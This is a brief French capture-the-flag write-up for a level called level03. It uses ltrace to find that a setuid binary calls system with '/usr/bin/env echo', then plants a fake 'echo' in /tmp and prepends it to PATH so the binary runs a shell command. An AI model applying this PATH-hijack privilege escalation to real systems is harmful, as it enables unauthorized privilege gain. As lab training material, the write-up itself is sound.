Reflexe:
```bash
ls -la
```

--> On a un executable : **./level03** (cree par flag03)
--> Cela print "Exploit me"

en fesant:
```bash
ltrace ./level03
```
On voit un appel ``system /usr/bin/env echo``.

--> On peut donc remplacer le echo par ce qu'on veut.

```bash
echo "/bin/sh -c getflag" > /tmp/echo
chmod +x /tmp/echo
export PATH=/tmp:$PATH
./level03
```